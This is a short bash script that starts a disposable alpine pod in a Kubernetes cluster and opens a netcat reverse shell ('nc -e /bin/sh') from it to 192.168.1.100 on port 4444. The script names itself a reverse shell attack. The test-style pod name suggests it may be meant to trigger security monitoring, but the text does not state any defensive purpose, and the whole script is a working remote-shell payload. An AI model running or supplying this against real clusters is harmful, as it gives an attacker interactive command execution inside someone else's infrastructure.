#!/bin/bash
echo "=== Running Reverse Shell Attack ==="
kubectl run test-rshell --image=alpine --restart=Never --rm -it -- /bin/sh -c "
  nc -e /bin/sh 192.168.1.100 4444 2>/dev/null &
  sleep 20
"